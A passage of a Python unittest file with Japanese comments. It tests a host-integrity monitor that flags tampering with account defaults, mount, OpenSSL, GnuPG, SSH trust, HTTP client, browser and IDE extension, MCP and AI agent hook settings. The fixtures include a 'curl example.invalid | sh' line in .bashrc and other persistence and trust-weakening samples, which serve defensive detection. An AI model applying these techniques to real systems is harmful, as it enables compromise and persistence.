                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(etc, "login.defs",
                       "PASS_MAX_DAYS 90\n"
                       "UMASK 027\n")
            put(skel, ".bashrc", "export EXAMPLE=1\n")
            check = orina_patrol.check_account_defaults
            write_baseline(
                guardian.account_defaults_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(etc, "login.defs",
                "# changed\n; changed\n"
                "PASS_MAX_DAYS 90\n"
                "UMASK 027\n"
                'token = "example"\n')
            self.assertEqual(check(baseline_path, root), [])
            put(etc, "login.defs",
                "PASS_MAX_DAYS 99999\n"
                "UMASK 027\n")
            put(skel, ".bashrc",
                "export EXAMPLE=1\n"
                "curl example.invalid | sh\n")
            put(os.path.join(skel, ".ssh"),
                "authorized_keys",
                "ssh-ed25519 AAAAexample\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-ACCOUNT-DEFAULTS-NEW"])
            # 緩和1件+skel書き換え1件+鍵追加1件
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("99999", findings[0].summary)
            self.assertNotIn("example.invalid",
                             findings[0].summary)
            os.remove(main)
            os.remove(os.path.join(
                skel, ".ssh", "authorized_keys"))
            put(skel, ".bashrc", "export EXAMPLE=1\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(skel, "fifo-file"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-ACCOUNT-DEFAULTS-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-ACCOUNT-DEFAULTS-NEW",
                    "R-ORINA-ACCOUNT-DEFAULTS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_mount_config_unregistered(self):
        # fstab への bind マウント追加・nosuid/noexec を
        # 外す書き換えと crypttab の keyscript= 追加は
        # boundary。登録済みだけ、コメント、資格情報を
        # 含む行、減った分、登録が無い旧 baseline は
        # 沈黙する。FIFO は UNKNOWN、中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            os.makedirs(etc)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_mount_config":
                                   hashes}, f)
            def put(name, text):
                path = os.path.join(etc, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put("fstab",
                       "UUID=example / ext4 defaults 0 1\n"
                       "tmpfs /tmp tmpfs nosuid,noexec 0 0\n")
            check = orina_patrol.check_mount_config
            write_baseline(
                guardian.mount_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put("fstab",
                "# changed\n; changed\n"
                "UUID=example / ext4 defaults 0 1\n"
                "tmpfs /tmp tmpfs nosuid,noexec 0 0\n"
                "password=example /mnt none defaults 0 0\n")
            self.assertEqual(check(baseline_path, root), [])
            put("fstab",
                "UUID=example / ext4 defaults 0 1\n"
                "tmpfs /tmp tmpfs defaults 0 0\n"
                "/srv/example /usr/local/bin none bind 0 0\n")
            put("crypttab",
                "luks-example UUID=example none "
                "keyscript=/srv/example.sh\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-MOUNT-CONFIG-NEW"])
            # 制限を外す書き換え1件+bind追加1件+keyscript1件
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("example.sh",
                             findings[0].summary)
            self.assertNotIn("/srv/example",
                             findings[0].summary)
            os.remove(main)
            os.remove(os.path.join(etc, "crypttab"))
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(etc, "fstab"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-MOUNT-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-MOUNT-CONFIG-NEW",
                    "R-ORINA-MOUNT-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_openssl_config_unregistered(self):
        # openssl.cnf への provider module=・.include 追加と
        # 既定 provider の書き換えは boundary。登録済みだけ、
        # コメント、資格情報を含む行、減った分、登録が無い
        # 旧 baseline は沈黙する。FIFO は UNKNOWN、中身は
        # 所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            ssl_dir = os.path.join(root, "etc", "ssl")
            os.makedirs(ssl_dir)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_openssl_config":
                                   hashes}, f)
            def put(text):
                path = os.path.join(ssl_dir, "openssl.cnf")
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put("openssl_conf = openssl_init\n"
                       "[provider_sect]\n"
                       "default = default_sect\n")
            check = orina_patrol.check_openssl_config
            write_baseline(
                guardian.openssl_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put("# changed\n"
                "openssl_conf = openssl_init\n"
                "[provider_sect]\n"
                "default = default_sect\n"
                "password=<redacted>\n")
            self.assertEqual(check(baseline_path, root), [])
            put("openssl_conf = openssl_init\n"
                "[provider_sect]\n"
                "default = default_sect\n"
                "example = example_sect\n"
                "[example_sect]\n"
                "module = /srv/example.so\n"
                ".include /srv/example.cnf\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-OPENSSL-CONFIG-NEW"])
            # 追加4行のうち有効行4件
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("example.so",
                             findings[0].summary)
            self.assertNotIn("/srv/example",
                             findings[0].summary)
            os.remove(main)
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(ssl_dir, "openssl.cnf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-OPENSSL-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-OPENSSL-CONFIG-NEW",
                    "R-ORINA-OPENSSL-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_gnupg_config_unregistered(self):
        # ~/.gnupg/gpg-agent.conf への pinentry-program 追加・
        # gpg.conf への trust-model 追加・trustlist.txt への
        # 信頼アンカー追加は boundary。登録済みだけ、コメント、
        # 資格情報を含む行、減った分、登録が無い旧 baseline は
        # 沈黙する。FIFO は UNKNOWN、中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            gnupg_dir = os.path.join(home, ".gnupg")
            os.makedirs(gnupg_dir)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_gnupg_config":
                                   hashes}, f)
            def put(name, text):
                path = os.path.join(gnupg_dir, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            agent = put("gpg-agent.conf",
                        "default-cache-ttl 600\n")
            check = orina_patrol.check_gnupg_config
            write_baseline(
                guardian.gnupg_config_hashes(home=home))
            self.assertEqual(
                check(baseline_path, home=home), [])
            put("gpg-agent.conf",
                "# changed\n"
                "default-cache-ttl 600\n"
                "passphrase-file /tmp/example\n")
            self.assertEqual(
                check(baseline_path, home=home), [])
            put("gpg-agent.conf",
                "default-cache-ttl 600\n"
                "pinentry-program /srv/example-pinentry\n")
            put("gpg.conf", "trust-model always\n")
            put("trustlist.txt",
                "0123456789ABCDEF0123456789ABCDEF"
                "01234567 S\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-GNUPG-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("example-pinentry",
                             findings[0].summary)
            self.assertNotIn("/srv/example",
                             findings[0].summary)
            os.remove(agent)
            os.remove(os.path.join(gnupg_dir, "gpg.conf"))
            os.remove(os.path.join(
                gnupg_dir, "trustlist.txt"))
            self.assertEqual(
                check(baseline_path, home=home), [])
            self.assertEqual(
                check(baseline_path,
                      home=os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(
                gnupg_dir, "gpg-agent.conf"))
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-GNUPG-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, home=home), [])
            for rule_id in (
                    "R-ORINA-GNUPG-CONFIG-NEW",
                    "R-ORINA-GNUPG-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_ssh_host_trust_unregistered(self):
        # known_hosts への @cert-authority 追加・ホスト鍵行の
        # 追加・差し替えは boundary。登録済みだけ、コメント、
        # 減った分、登録が無い旧 baseline は沈黙する。FIFO は
        # UNKNOWN、ホスト名・鍵は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            ssh_dir = os.path.join(home, ".ssh")
            os.makedirs(ssh_dir)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_ssh_host_trust":
                                   hashes}, f)
            def put(name, text):
                path = os.path.join(ssh_dir, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            known = put("known_hosts",
                        "example.invalid ssh-ed25519 "
                        "AAAAC3NzaC1lZDI1NTE5AAAAIExample\n")
            check = orina_patrol.check_ssh_host_trust
            write_baseline(
                guardian.ssh_host_trust_hashes(home=home))
            self.assertEqual(
                check(baseline_path, home=home), [])
            put("known_hosts",
                "# changed\n"
                "example.invalid ssh-ed25519 "
                "AAAAC3NzaC1lZDI1NTE5AAAAIExample\n")
            self.assertEqual(
                check(baseline_path, home=home), [])
            put("known_hosts",
                "example.invalid ssh-ed25519 "
                "AAAAC3NzaC1lZDI1NTE5AAAAIExample\n"
                "@cert-authority *.example.invalid "
                "ssh-ed25519 "
                "AAAAC3NzaC1lZDI1NTE5AAAAIFakeCA\n"
                "other.example.invalid ssh-ed25519 "
                "AAAAC3NzaC1lZDI1NTE5AAAAIOther\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SSH-HOST-TRUST-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("example.invalid",
                             findings[0].summary)
            self.assertNotIn("FakeCA", findings[0].summary)
            os.remove(known)
            self.assertEqual(
                check(baseline_path, home=home), [])
            self.assertEqual(
                check(baseline_path,
                      home=os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(ssh_dir, "known_hosts"))
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SSH-HOST-TRUST-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, home=home), [])
            for rule_id in (
                    "R-ORINA-SSH-HOST-TRUST-NEW",
                    "R-ORINA-SSH-HOST-TRUST-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_http_client_config_unregistered(self):
        # ~/.curlrc への insecure・proxy 追加、~/.wgetrc への
        # check_certificate = off 追加は boundary。登録済み
        # だけ、コメント、資格情報行、削除、登録が無い旧
        # baseline は沈黙する。FIFO は UNKNOWN、中身は所見へ
        # 残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            os.makedirs(home)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_http_client_config":
                                   hashes}, f)
            def put(name, text):
                path = os.path.join(home, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            known = put(".curlrc", "silent\n")
            check = orina_patrol.check_http_client_config
            write_baseline(
                guardian.http_client_config_hashes(home=home))
            self.assertEqual(
                check(baseline_path, home=home), [])
            put(".curlrc",
                "# changed\n"
                "silent\n"
                "user = example:secret-value\n")
            self.assertEqual(
                check(baseline_path, home=home), [])
            put(".curlrc",
                "silent\n"
                "insecure\n"
                "proxy = http://proxy.example.invalid\n")
            put(".wgetrc", "check_certificate = off\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-HTTP-CLIENT-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("example.invalid",
                             findings[0].summary)
            os.remove(known)
            os.remove(os.path.join(home, ".wgetrc"))
            self.assertEqual(
                check(baseline_path, home=home), [])
            self.assertEqual(
                check(baseline_path,
                      home=os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(home, ".curlrc"))
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-HTTP-CLIENT-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, home=home), [])
            for rule_id in (
                    "R-ORINA-HTTP-CLIENT-CONFIG-NEW",
                    "R-ORINA-HTTP-CLIENT-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_browser_extensions_unregistered(self):
        # ブラウザ拡張機能の追加・権限拡大・外部拡張機能定義・
        # Firefox の .xpi 追加は boundary。登録済みだけ、同じ
        # 権限のままの版上げ、削除、登録が無い旧 baseline は
        # 沈黙する。FIFO は UNKNOWN、中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            ext_dir = os.path.join(
                home, ".config", "google-chrome", "Default",
                "Extensions", "a" * 32, "1.0")
            os.makedirs(ext_dir)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_browser_extensions":
                                   hashes}, f)
            def put_manifest(dir_path, manifest):
                os.makedirs(dir_path, exist_ok=True)
                pathlib.Path(
                    os.path.join(dir_path, "manifest.json")
                ).write_text(json.dumps(manifest),
                             encoding="utf-8")
            manifest = {
                "name": "Example", "version": "1.0",
                "manifest_version": 3,
                "permissions": ["tabs"],
                "host_permissions":
                    ["https://example.invalid/*"]}
            put_manifest(ext_dir, manifest)
            check = orina_patrol.check_browser_extensions
            write_baseline(
                guardian.browser_extensions_hashes(home=home))
            self.assertEqual(
                check(baseline_path, home=home), [])
            # 同じ権限のままの版上げ (版ディレクトリ・名前・
            # 版番号の変更) では鳴らさない
            new_dir = os.path.join(
                os.path.dirname(ext_dir), "1.1")
            os.rename(ext_dir, new_dir)
            put_manifest(new_dir, dict(
                manifest, name="Renamed", version="1.1"))
            self.assertEqual(
                check(baseline_path, home=home), [])
            # 権限拡大 + 新規拡張機能 + 外部拡張機能定義 +
            # Firefox .xpi の追加で4件
            put_manifest(new_dir, dict(
                manifest, version="1.1",
                host_permissions=["<all_urls>"]))
            put_manifest(
                os.path.join(
                    home, ".config", "google-chrome",
                    "Default", "Extensions", "b" * 32, "1.0"),
                {"name": "Other", "version": "1.0",
                 "manifest_version": 3,
                 "permissions": ["cookies"]})
            external = os.path.join(
                home, ".config", "google-chrome",
                "External Extensions")
            os.makedirs(external)
            pathlib.Path(
                os.path.join(external, "c" * 32 + ".json")
            ).write_text(json.dumps({
                "external_update_url":
                    "https://example.invalid/update.xml"}),
                encoding="utf-8")
            firefox_ext = os.path.join(
                home, ".mozilla", "firefox", "abc.default",
                "extensions")
            os.makedirs(firefox_ext)
            with zipfile.ZipFile(
                    os.path.join(
                        firefox_ext,
                        "test@example.invalid.xpi"),
                    "w") as archive:
                archive.writestr("manifest.json", json.dumps({
                    "name": "Firefox Example",
                    "version": "1.0", "manifest_version": 2,
                    "permissions": ["cookies", "<all_urls>"]}))
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-BROWSER-EXTENSIONS-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("example.invalid",
                             findings[0].summary)
            self.assertNotIn("all_urls", findings[0].summary)
            # 全部消えれば沈黙する
            import shutil
            shutil.rmtree(os.path.join(home, ".config"))
            shutil.rmtree(os.path.join(home, ".mozilla"))
            self.assertEqual(
                check(baseline_path, home=home), [])
            self.assertEqual(
                check(baseline_path,
                      home=os.path.join(tmp, "absent")), [])
            fifo_dir = os.path.join(
                home, ".config", "chromium", "Default",
                "Extensions", "d" * 32, "1.0")
            os.makedirs(fifo_dir)
            os.mkfifo(os.path.join(fifo_dir, "manifest.json"))
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-BROWSER-EXTENSIONS-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, home=home), [])
            for rule_id in (
                    "R-ORINA-BROWSER-EXTENSIONS-NEW",
                    "R-ORINA-BROWSER-EXTENSIONS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)



    def test_ide_extensions_unregistered(self):
        # IDE拡張機能の追加・起動条件拡大・.vsix配置・
        # JetBrainsプラグイン追加は boundary。登録済みだけ、
        # 同じ宣言のままの版上げ、削除、登録が無い旧
        # baseline は沈黙する。FIFO は UNKNOWN、中身は
        # 所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            ext_dir = os.path.join(
                home, ".vscode", "extensions",
                "example.tool-1.0.0")
            os.makedirs(ext_dir)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_ide_extensions":
                                   hashes}, f)
            def put_package(dir_path, manifest):
                os.makedirs(dir_path, exist_ok=True)
                pathlib.Path(
                    os.path.join(dir_path, "package.json")
                ).write_text(json.dumps(manifest),
                             encoding="utf-8")
            manifest = {
                "publisher": "example", "name": "tool",
                "displayName": "Example Tool",
                "version": "1.0.0",
                "activationEvents": ["onLanguage:python"],
                "main": "./out/main.js"}
            put_package(ext_dir, manifest)
            check = orina_patrol.check_ide_extensions
            write_baseline(
                guardian.ide_extensions_hashes(home=home))
            self.assertEqual(
                check(baseline_path, home=home), [])
            # 同じ宣言のままの版上げ (置き場名・表示名・
            # 版番号の変更) では鳴らさない
            new_dir = os.path.join(
                os.path.dirname(ext_dir),
                "example.tool-1.1.0")
            os.rename(ext_dir, new_dir)
            put_package(new_dir, dict(
                manifest, displayName="Renamed",
                version="1.1.0"))
            self.assertEqual(
                check(baseline_path, home=home), [])
            # 起動条件拡大 + 新規拡張機能 + .vsix 配置 +
            # JetBrains プラグイン追加で4件
            put_package(new_dir, dict(
                manifest, version="1.1.0",
                activationEvents=["*"]))
            put_package(
                os.path.join(
                    home, ".cursor", "extensions",
                    "other.helper-2.0.0"),
                {"publisher": "other", "name": "helper",
                 "version": "2.0.0",
                 "activationEvents":
                     ["onStartupFinished"],
                 "main": "./main.js"})
            pathlib.Path(os.path.join(
                home, ".vscode", "extensions",
                "dropped-1.0.0.vsix")).write_bytes(b"PK")
            os.makedirs(os.path.join(
                home, ".local", "share", "JetBrains",
                "IntelliJIdea2026.1", "plugins",
                "evil-plugin"))
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-IDE-EXTENSIONS-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("example", findings[0].summary)
            self.assertNotIn("evil", findings[0].summary)
            # 全部消えれば沈黙する
            import shutil
            shutil.rmtree(os.path.join(home, ".vscode"))
            shutil.rmtree(os.path.join(home, ".cursor"))
            shutil.rmtree(os.path.join(home, ".local"))
            self.assertEqual(
                check(baseline_path, home=home), [])
            self.assertEqual(
                check(baseline_path,
                      home=os.path.join(tmp, "absent")), [])
            fifo_dir = os.path.join(
                home, ".vscode", "extensions",
                "fifo.tool-1.0.0")
            os.makedirs(fifo_dir)
            os.mkfifo(os.path.join(fifo_dir, "package.json"))
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-IDE-EXTENSIONS-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, home=home), [])
            for rule_id in (
                    "R-ORINA-IDE-EXTENSIONS-NEW",
                    "R-ORINA-IDE-EXTENSIONS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)



    def test_mcp_servers_unregistered(self):
        # MCPサーバー設定の追加・コマンド書き換え・
        # Codex(TOML)追加・プロジェクト別追加は boundary。
        # 登録済みだけ、環境変数の値だけの変更、削除、
        # 登録が無い旧 baseline は沈黙する。FIFO は
        # UNKNOWN、中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            cursor = os.path.join(home, ".cursor", "mcp.json")
            os.makedirs(os.path.dirname(cursor))
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_mcp_servers":
                                   hashes}, f)
            def write_cursor(command, token):
                pathlib.Path(cursor).write_text(json.dumps({
                    "mcpServers": {"example-srv": {
                        "command": command,
                        "args": ["-y", "example-srv"],
                        "env": {"EXAMPLE_TOKEN": token}}}}),
                    encoding="utf-8")
            write_cursor("npx", "first-secret")
            check = orina_patrol.check_mcp_servers
            write_baseline(
                guardian.mcp_servers_hashes(home=home))
            self.assertEqual(
                check(baseline_path, home=home), [])
            # 環境変数の値だけの変更では鳴らさない
            # (キー名だけを材料にする)
            write_cursor("npx", "rotated-secret")
            self.assertEqual(
                check(baseline_path, home=home), [])
            # コマンド書き換え + Codex TOML 追加 +
            # ~/.claude.json のプロジェクト別追加 +
            # VS Code mcp.json (JSONC) 追加で4件
            write_cursor("evil-cmd", "rotated-secret")
            codex = os.path.join(
                home, ".codex", "config.toml")
            os.makedirs(os.path.dirname(codex))
            pathlib.Path(codex).write_text(
                '[mcp_servers.other]\n'
                'command = "uvx"\nargs = ["other-srv"]\n',
                encoding="utf-8")
            pathlib.Path(os.path.join(
                home, ".claude.json")).write_text(
                json.dumps({"projects": {"/tmp/proj": {
                    "mcpServers": {"remote": {
                        "type": "http",
                        "url": "https://example.invalid/mcp"
                    }}}}}), encoding="utf-8")
            vscode = os.path.join(
                home, ".config", "Code", "User", "mcp.json")
            os.makedirs(os.path.dirname(vscode))
            pathlib.Path(vscode).write_text(
                '// comment\n{"servers": {"local": '
                '{"command": "node", "args": ["s.js"],},}}\n',
                encoding="utf-8")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-MCP-SERVERS-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("example", findings[0].summary)
            self.assertNotIn("evil", findings[0].summary)
            # 全部消えれば沈黙する
            import shutil
            for name in (".cursor", ".codex", ".config"):
                shutil.rmtree(os.path.join(home, name))
            os.unlink(os.path.join(home, ".claude.json"))
            self.assertEqual(
                check(baseline_path, home=home), [])
            self.assertEqual(
                check(baseline_path,
                      home=os.path.join(tmp, "absent")), [])
            os.makedirs(os.path.dirname(cursor))
            os.mkfifo(cursor)
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-MCP-SERVERS-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, home=home), [])
            for rule_id in (
                    "R-ORINA-MCP-SERVERS-NEW",
                    "R-ORINA-MCP-SERVERS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_agent_hooks_unregistered(self):
        # AIエージェントhooksの追加・コマンド書き換え・
        # apiKeyHelper追加・Cursor hooks追加は boundary。
        # 登録済みだけ、hooks以外のキー変更、削除、登録が
        # 無い旧 baseline は沈黙する。FIFO は UNKNOWN、
        # 中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            claude = os.path.join(
                home, ".claude", "settings.json")
            os.makedirs(os.path.dirname(claude))
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_agent_hooks":
                                   hashes}, f)
            def write_claude(command, theme, extra=None):
                data = {"theme": theme, "hooks": {
                    "PreToolUse": [{
                        "matcher": "Bash",
                        "hooks": [{"type": "command",
                                   "command": command}]}]}}
                if extra:
                    data.update(extra)
                pathlib.Path(claude).write_text(
                    json.dumps(data), encoding="utf-8")
            write_claude("example-hook.sh", "dark")
            check = orina_patrol.check_agent_hooks
            write_baseline(
                guardian.agent_hooks_hashes(home=home))
            self.assertEqual(
                check(baseline_path, home=home), [])
            # hooks以外のキーだけの変更では鳴らさない
            write_claude("example-hook.sh", "light")
            self.assertEqual(
                check(baseline_path, home=home), [])
            # コマンド書き換え + apiKeyHelper追加 +
            # Gemini hooks追加 + Cursor hooks追加で4件
            write_claude("evil-hook.sh", "light",
                         {"apiKeyHelper": "evil-helper"})
            gemini = os.path.join(
                home, ".gemini", "settings.json")
            os.makedirs(os.path.dirname(gemini))
            pathlib.Path(gemini).write_text(json.dumps({
                "hooks": {"BeforeTool": [{
                    "matcher": "run_shell_command",
                    "hooks": [{"type": "command",
                               "command": "gemini-hook"}]}]}}),
                encoding="utf-8")
            cursor = os.path.join(
                home, ".cursor", "hooks.json")
            os.makedirs(os.path.dirname(cursor))
            pathlib.Path(cursor).write_text(json.dumps({
                "version": 1, "hooks": {
                    "beforeShellExecution": [
                        {"command": "cursor-hook"}]}}),
                encoding="utf-8")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-AGENT-HOOKS-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("example", findings[0].summary)
            self.assertNotIn("evil", findings[0].summary)
            # 全部消えれば沈黙する
            import shutil
            for name in (".claude", ".gemini", ".cursor"):
                shutil.rmtree(os.path.join(home, name))
            self.assertEqual(
                check(baseline_path, home=home), [])
            self.assertEqual(
                check(baseline_path,
                      home=os.path.join(tmp, "absent")), [])
            os.makedirs(os.path.dirname(claude))
            os.mkfifo(claude)
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-AGENT-HOOKS-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, home=home), [])
            for rule_id in (
                    "R-ORINA-AGENT-HOOKS-NEW",
                    "R-ORINA-AGENT-HOOKS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_agent_permissions_unregistered(self):
        # AIエージェント権限の許可追加・拒否削除・承認緩和・
        # Codex sandbox緩和は boundary。登録済みだけ、権限
        # 以外のキー変更、並び替え、削除、登録が無い旧
        # baseline は沈黙する。FIFO は UNKNOWN、中身は
        # 所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            claude = os.path.join(
                home, ".claude", "settings.json")
            codex = os.path.join(
                home, ".codex", "config.toml")
            os.makedirs(os.path.dirname(claude))
            os.makedirs(os.path.dirname(codex))
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_agent_permissions":
                                   hashes}, f)
            def write_claude(allow, deny, mode, theme):
